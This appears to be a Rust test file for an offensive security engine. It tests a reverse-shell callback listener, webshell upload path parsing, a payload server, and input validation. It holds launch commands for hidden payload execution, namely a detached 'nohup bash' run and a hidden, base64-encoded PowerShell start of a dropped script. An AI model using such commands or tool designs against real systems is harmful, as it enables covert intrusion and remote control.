    // 超帽（4KB——exec-drop base64 后须进执行通道命令帽）。
    let big = format!("{}{{callback_host}}", "x".repeat(5 * 1024));
    let e = super::cshell::cs_render_template(
        &format!("{big} {{callback_port}} {{token}}"),
        "h",
        1,
        "tok-12345678",
    )
    .unwrap_err();
    assert!(e.contains("超帽"), "got: {e}");
}

/// 回连值域校验纯函数：callback_host / token / filename / field 边界——
/// 直替进模板引号语境的字符面 + 路径穿越面。
#[test]
fn cs_validate_value_domains() {
    // host：IP / 域名 / IPv6 字面方括号放行；引号/空白/反斜杠/花括号拒。
    for ok in ["10.0.0.1", "edge.example.com", "[::1]", "host-7.internal"] {
        super::cshell::cs_validate_host(ok).unwrap_or_else(|e| panic!("host {ok} 应放行: {e}"));
    }
    for bad in ["", "a b", "host'x", "host\\x", "{host}", "x\ny"] {
        let e = super::cshell::cs_validate_host(bad).unwrap_err();
        assert!(e.contains("callback_host"), "host {bad:?} 拒因: {e}");
    }
    // host 超长（>253）。
    let long = "a".repeat(254);
    assert!(super::cshell::cs_validate_host(&long).is_err());
    // token：8..=64 字母数字 _ -；短/长/空白/引号拒。
    assert!(super::cshell::cs_validate_token("tok12345").is_ok());
    assert!(super::cshell::cs_validate_token("a1b2c3d4e5f6_A-B").is_ok());
    assert!(
        super::cshell::cs_validate_token("short7").is_err(),
        "7 字符拒"
    );
    assert!(super::cshell::cs_validate_token(&"x".repeat(65)).is_err());
    assert!(
        super::cshell::cs_validate_token("tok 1234").is_err(),
        "空白拒"
    );
    assert!(
        super::cshell::cs_validate_token("tok'1234").is_err(),
        "引号拒"
    );
    // filename：普通名放行；穿越/隐藏/分隔符/引号拒。
    assert!(super::cshell::cs_validate_filename("gc_probe.php").is_ok());
    assert!(
        super::cshell::cs_validate_filename("a b.php").is_ok(),
        "空格放行（校验器只拒分隔符/引号/保留字符）"
    );
    for bad in [
        ".hidden.php",
        "..x.php",
        "a/b.php",
        "a\\b.php",
        "a?b",
        "a'b",
    ] {
        assert!(
            super::cshell::cs_validate_filename(bad).is_err(),
            "filename {bad:?} 应拒"
        );
    }
    // field：上传面文件字段名——字母数字与 _ . -。
    assert!(super::cshell::cs_validate_field("f").is_ok());
    assert!(super::cshell::cs_validate_field("file_up-1.x").is_ok());
    for bad in ["a b", "a/b", "a'b", ""] {
        assert!(
            super::cshell::cs_validate_field(bad).is_err(),
            "field {bad:?} 应拒"
        );
    }
}

/// cs_host_ip 地址形态归一（出口地址探测的输入面）：裸 IP / scheme:// /
/// IP:port / 路径 query 尾巴 / IPv6 方括号；域名形态不解析（None）。
#[test]
fn cs_host_ip_forms() {
    let ip = |s: &str| super::cshell::cs_host_ip(s).map(|i| i.to_string());
    assert_eq!(ip("10.0.0.7").as_deref(), Some("10.0.0.7"));
    assert_eq!(ip("10.0.0.7:8080").as_deref(), Some("10.0.0.7"));
    assert_eq!(
        ip("http://10.0.0.7:8080/upload.php").as_deref(),
        Some("10.0.0.7")
    );
    assert_eq!(
        ip("https://10.0.0.7/x?y=1#frag").as_deref(),
        Some("10.0.0.7")
    );
    assert_eq!(ip("[::1]:4444").as_deref(), Some("::1"));
    assert_eq!(ip("http://[::1]:8080/x").as_deref(), Some("::1"));
    assert_eq!(ip("example.com"), None, "域名不解析——显式传 callback_host");
    assert_eq!(ip("http://example.com/x"), None);
    assert_eq!(ip(""), None);
}

/// cs_trigger_from_echo 回显路径解析：带目录回显采信（echo 臂）/ 同目录
/// 回显不采信（走 derived 推导）/ 文件系统绝对路径不采信 / `./` 前缀归一。
#[test]
fn cs_trigger_from_echo_forms() {
    // 带目录回显 → 相对路径采信。
    assert_eq!(
        super::cshell::cs_trigger_from_echo("saved: uploads/gc.php ok", "gc.php").as_deref(),
        Some("uploads/gc.php")
    );
    // 深目录 + 尾随内容边界。
    assert_eq!(
        super::cshell::cs_trigger_from_echo("moved to var/site/gc.php!", "gc.php").as_deref(),
        Some("var/site/gc.php")
    );
    // 同目录回显（文件名即全路径）→ 不采信（derived 推导兜底）。
    assert_eq!(
        super::cshell::cs_trigger_from_echo("saved: gc.php", "gc.php"),
        None
    );
    // `./` 前缀归一后同名 → 不采信。
    assert_eq!(
        super::cshell::cs_trigger_from_echo("ok ./gc.php", "gc.php"),
        None
    );
    // 文件系统绝对路径 → 不采信（Web 可达地址须显式 trigger_url）。
    assert_eq!(
        super::cshell::cs_trigger_from_echo("written /var/www/gc.php", "gc.php"),
        None
    );
    // 文件名不在场 → None。
    assert_eq!(
        super::cshell::cs_trigger_from_echo("no mention here", "gc.php"),
        None
    );
}

/// cs_launch_cmds 双壳命令形态：sh 直形态（nohup 脱管 + 解释器点名——
/// bash 包点名 bash 不是 sh）+ cmd 壳 EncodedCommand（解码回 UTF-16LE
/// 验 Start-Process 形态 + 引号包裹路径带空格不变形）+ 不支持组合诚实拒
/// + 投放形态词表全量在册（cs_launch_mode::ALL 消费面）。
#[test]
fn cs_launch_cmds_shapes() {
    // sh 壳：bash 包点名 bash（dash 无 /dev/tcp——包名即解释器承诺）。
    let (interp, launch) = Engine::cs_launch_cmds("bash", "/tmp/gc.sh", "sh").unwrap();
    assert!(
        interp.contains("command -v bash") && interp.contains("GCSH_OK"),
        "预检形态: {interp}"
    );
    assert_eq!(
        launch, "nohup bash '/tmp/gc.sh' >/dev/null 2>&1 </dev/null &",
        "sh 壳拉起形态（三流重定向脱管）"
    );
    // python 包解释器探测瀑布（python3 优先回落 python）。
    let (interp, _) = Engine::cs_launch_cmds("python", "/tmp/gc.py", "sh").unwrap();
    assert!(
        interp.contains("command -v python3 || command -v python"),
        "python 解释器探测: {interp}"
    );
    // cmd 壳：EncodedCommand 解码回脚本——外层命令行零引号，路径带空格稳。
    let (interp, launch) =
        Engine::cs_launch_cmds("powershell", "C:\\win tmp\\gc.ps1", "cmd").unwrap();
    assert_eq!(interp, "where powershell >nul 2>&1 && echo GCSH_OK");
    let enc = launch
        .strip_prefix("powershell -NoProfile -WindowStyle Hidden -EncodedCommand ")
        .expect("cmd 壳拉起形态: {launch}");
    use base64::Engine as _;
    let raw = base64::engine::general_purpose::STANDARD
        .decode(enc)
        .expect("EncodedCommand base64");
    let units: Vec<u16> = raw
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    let script = String::from_utf16(&units).expect("UTF-16LE 脚本");
    assert!(
        script.contains("Start-Process -WindowStyle Hidden -FilePath 'powershell'"),
        "cmd 壳脚本形态: {script}"
    );
    assert!(
        script.contains("-File \"C:\\win tmp\\gc.ps1\""),
        "路径带空格在内层引号里不变形: {script}"
    );
    // 不支持组合诚实拒（jsp/asps 是 Web 容器解析形态——没有进程拉起臂）。
    let e = Engine::cs_launch_cmds("jsp", "/tmp/gc.jsp", "sh").unwrap_err();
    assert!(e.contains("sh 壳下无 jsp"), "got: {e}");
    let e = Engine::cs_launch_cmds("asp", "C:\\x\\gc.asp", "cmd").unwrap_err();
    assert!(e.contains("cmd 壳下无 asp"), "got: {e}");
    // 投放形态词表全量在册（cs_launch_mode::ALL 消费——新形态落表即被
    // 这里看见，漏 modes.contains 分支的语言包不会静默进投放）。
    for mode in crate::model::cs_launch_mode::ALL {
        assert!(
            crate::model::CS_LANG_LAUNCH
                .iter()
                .any(|(_, _, ms)| ms.contains(&mode)),
            "投放形态 {mode} 无任何语言包支持——ALL 词表与表脱节"
        );
    }
}

/// 载荷分发事件面稳态静默回归锁（2026-12-07 spam bug）：未启用且未监听
/// 的稳态 tick 不发迁移事件——旧实现把 (None, None) 当迁移，disabled 期间
/// 每 ~300ms 发一条 `payload.server {"action":"stopped"}` 灌审计流。启停
/// 各发一次的迁移语义 + 稳态零事件，双臂钉死。
#[test]
fn payload_server_steady_state_emits_no_events() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    // 臂一：从未启用的稳态——同步 tick ×2 + 让 background supervisor 过
    // 两个周期，全程零事件。
    engine.payload_server_tick();
    engine.payload_server_tick();
    std::thread::sleep(Duration::from_millis(700));
    let n = read_event_lines(&env)
        .iter()
        .filter(|e| e["type"] == crate::model::event_type::PAYLOAD_SERVER)
        .count();
    assert_eq!(n, 0, "未启用稳态 tick 发迁移事件（spam 回归）");

    // 臂二：启用→停用恰好各一次迁移事件——稳态（含后续空转 tick）不再
    // 重复；estop 解绑同语义（只在真解绑时发一次）。
    engine.payload_serve(true, Some(0)).unwrap();
    engine.payload_server_tick(); // bind → listening 一次
    engine.payload_serve(false, None).unwrap();
    engine.payload_server_tick(); // unbind → stopped 一次
    engine.payload_server_tick();
    std::thread::sleep(Duration::from_millis(700));
    let actions: Vec<String> = read_event_lines(&env)
        .iter()
        .filter(|e| e["type"] == crate::model::event_type::PAYLOAD_SERVER)
        .filter_map(|e| e["payload"]["action"].as_str().map(str::to_string))
        .collect();
    assert_eq!(
        actions,
        vec!["listening".to_string(), "stopped".to_string()],
        "启停各一次迁移事件，稳态零事件: {actions:?}"
    );
}

// ---------------------------------------------------------------------------
// 反弹回连监听面（CS——supervisor tick 稳态语义）
// ---------------------------------------------------------------------------

/// 状态读取失败不停在位监听（Windows AV/索引器瞬时句柄是常态——读错解绑
/// 重绑 = 监听面翻动 + stopped/listening 事件对噪声）：服务中写坏状态文件
/// → tick 保持监听 + state_err 投影；文件修复读取恢复 → 自愈清投影；
/// 文件真被删走（Ok(None)）= 欲态消失正常解绑，不受此臂。
#[test]
fn cs_state_read_error_keeps_listener() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));
    let state_path = paths_of(&env).cshell_server_file();
    // 抓临时口（cs_listen port 0 拒——回连口要写死）。
    let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = probe.local_addr().unwrap().port();
    drop(probe);
    engine.cs_listen(true, Some(port)).unwrap();
    engine.cs_server_tick();
    let st = engine.cs_status().unwrap();
    assert_eq!(st["serving"], true, "首 tick 接管在位: {st}");
    assert_eq!(st["state_err"], serde_json::Value::Null, "初始无读错误");

    // 写坏状态文件 → load Err → 保持监听 + state_err 投影（无解绑）。
    let good = std::fs::read_to_string(&state_path).unwrap();
    std::fs::write(&state_path, "!!!! 损坏内容非 JSON !!!!").unwrap();
    engine.cs_server_tick();
    engine.cs_server_tick();
    let st = engine.cs_status().unwrap();
    assert_eq!(st["serving"], true, "读失败保持监听不解绑: {st}");
    assert!(
        st["state_err"]
            .as_str()
            .unwrap_or_default()
            .contains("读取失败"),
        "state_err 投影: {st}"
    );

    // 修复 → 读取恢复 → 自愈清投影。
    std::fs::write(&state_path, good).unwrap();
    engine.cs_server_tick();
    let st = engine.cs_status().unwrap();
    assert_eq!(
        st["state_err"],
        serde_json::Value::Null,
        "读取恢复清投影: {st}"
    );
    assert_eq!(st["serving"], true);

    // 对照臂：文件真被删走 = 欲态消失，正常解绑（state_err 不留旧账）。
    std::fs::remove_file(&state_path).unwrap();
    engine.cs_server_tick();
    let st = engine.cs_status().unwrap();
    assert_eq!(st["serving"], false, "缺席=欲态消失正常解绑: {st}");
    assert_eq!(st["state_err"], serde_json::Value::Null);
}

/// cs_wait 超时面双态注记 + 在册快照（真实环境实测回归：投放→回连亚秒级，
/// 操作员后布等必超时——旧注记只列「未触发/出口不通/token 失配」，把最常见
/// 的「回连先于等待窗到达」歧义藏进了失败叙事）。真握手入册一个会话后布等
/// （expect_host 必不匹配）→ matched false + registry 快照点名 + 注记指向
/// cs_list；空在册对照臂维持未触发叙事。顺带钉 cs_status 键名：在途握手数
/// （gauge）= handshakes_inflight（旧键名 handshakes 读作累计握手数的歧义
/// 改名回归锁）。
#[test]
fn cs_wait_timeout_snapshot_and_inflight_key() {
    let env = make_env(None);
    let engine = engine_at(&env, None, Arc::new(AtomicBool::new(false)));

    // 抓临时口（回连口要写死）。
    let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = probe.local_addr().unwrap().port();
    drop(probe);
    engine.cs_listen(true, Some(port)).unwrap();
    engine.cs_server_tick();
    let st = engine.cs_status().unwrap();
    assert_eq!(st["serving"], true, "监听在位: {st}");
    // 键名回归锁：在途握手 gauge = handshakes_inflight；旧键名不再在场。
    assert_eq!(st["handshakes_inflight"], 0, "在途握手 gauge 键: {st}");
    assert!(
        st.get("handshakes").is_none(),
        "旧键名 handshakes 已改名（累计/在途歧义）: {st}"
    );

    // 真握手入册一个会话（GC1 <token> <identity>），客户端流持出保活
    // （对端断 = 清扫出册，测试结束自然收场）。
    let token = st["token"].as_str().unwrap().to_string();
    let mut client = std::net::TcpStream::connect(("127.0.0.1", port)).unwrap();
    use std::io::Write as _;
    client
        .write_all(format!("GC1 {token} Linux test@www-data\n").as_bytes())
        .unwrap();
    let mut registered = false;
    for _ in 0..100 {
        // accept 泵在 tick 内（生产 = gouchen-cshell 线程周期驱动）——测试
        // 手动逐轮泵一次，连接才被受理进握手。
        engine.cs_server_tick();
        if engine.cs_list().unwrap()["count"].as_u64() == Some(1) {
            registered = true;
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    assert!(registered, "握手 2s 内未入册");
    let cs_id = engine.cs_list().unwrap()["sessions"][0]["cs_id"]
        .as_str()
        .unwrap()
        .to_string();

    // 布等（expect_host 必不匹配）→ 超时面：registry 快照点名在册会话，
    // 注记点破「先于等待窗到达」歧义并指向 cs_list，不伪装成未触发。
    let w = engine.cs_wait(Some(1), Some("203.0.113.9")).unwrap();
    assert_eq!(w["matched"], false);
    assert_eq!(w["registry"]["count"], 1, "在册快照: {w}");
    assert_eq!(
        w["registry"]["newest"]["cs_id"],
        cs_id.as_str(),
        "快照点名在册会话: {w}"
    );
    let note = w["note"].as_str().unwrap();
    assert!(note.contains("先于等待窗到达"), "注记点名歧义: {note}");
    assert!(note.contains("cs_list"), "注记指向核对面: {note}");

    // 对照臂：无在册会话的引擎超时 = 维持未触发叙事 + 空 registry。
    let env2 = make_env(None);
    let engine2 = engine_at(&env2, None, Arc::new(AtomicBool::new(false)));
    let probe2 = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port2 = probe2.local_addr().unwrap().port();
    drop(probe2);
    engine2.cs_listen(true, Some(port2)).unwrap();
    engine2.cs_server_tick();
    let w2 = engine2.cs_wait(Some(1), None).unwrap();
    assert_eq!(w2["matched"], false);
    assert_eq!(w2["registry"]["count"], 0, "空在册: {w2}");
    let note2 = w2["note"].as_str().unwrap();
    assert!(note2.contains("未触发"), "未触发叙事维持: {note2}");
}

/// BUG-20261216-002 回归锁：capture_confirm / capture_leverage 的 capture_id
/// 是工具入参、直达存储路径拼接——必须过 id_path 闸（check_id 死掉路径
/// 分隔符/盘符冒号），跨目录读 oracle 与条件性跨目录覆写在闸上诚实 Err。
/// 对照面：合法 id 逐臂正常走通（既库确认臂在 capture_lifecycle 测试覆盖）。
#[test]
fn capture_id_traversal_rejected_at_store_gate() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    for evil in ["../targets", "..\\targets", "a/b", "C:x"] {
        let e = engine
            .capture_confirm(
                evil,
                "http://10.0.0.7/a",
                None,
                None,
                None,
                Default::default(),
                None,
                None,
            )
            .unwrap_err();
        assert!(e.contains("非法字符"), "{evil}: {e}");
        let e2 = engine.capture_leverage(evil, None).unwrap_err();
        assert!(e2.contains("非法字符"), "{evil}: {e2}");
    }
}

/// BUG-20261216-005：ttl_days 毫秒换算溢出诚实拒——环绕会让 cutoff 前跳
/// （remove_older_than 回收面扩大的数据误删方向），消费面诚实拒不执行
/// 本轮 sweep。
#[test]
fn ttl_sweep_rejects_overflowing_ttl_days() {
    let env = make_env(Some(r#"{"engine":{"ttl_days":18446744073709551615}}"#));
    let p = paths_of(&env);
    p.ensure().unwrap();
    let engine = engine_at(&env, Some(fake_llm_success), no_estop());
    let err = engine.sweep_ttl().unwrap_err();
    assert!(err.contains("溢出"), "ttl_days 毫秒换算溢出诚实拒: {err}");
}

/// BUG-20261216-008：手编载荷清单坏条目（sha256 截短）——装载面此前不
/// 逐条校验（PayloadEntry::validate 文档声名「装载与写入口共用」但
/// PayloadStore::load 未消费），坏条目静默入册，payload_list 的 sha16
/// 展示切片越界 panic。修后装载口逐条诚实拒（Err 点名条目）。
#[test]
fn payload_manifest_bad_entry_honest_reject_at_load() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let manifest_dir = env.data_dir.join("payloads");
    std::fs::create_dir_all(&manifest_dir).unwrap();
    // 坏条目：sha256 只有 5 字符（合法条目 = 64 位 hex）。
    let manifest = r#"{"schema_version":1,"items":[{"payload_id":"p-x","sha256":"abcde","size":10,"note":"","obf":"none","added_ms":1}]}"#;
    std::fs::write(manifest_dir.join("manifest.json"), manifest).unwrap();
    let e = engine.payload_list().unwrap_err();
    assert!(e.contains("p-x"), "装载口点名坏条目: {e}");
    // script/script 分发同消费 load——同样诚实拒不再静默。
    let e2 = engine
        .script_run("p-x", "sh", None, None, None)
        .unwrap_err();
    assert!(e2.contains("p-x"), "script 消费面同闸: {e2}");
}
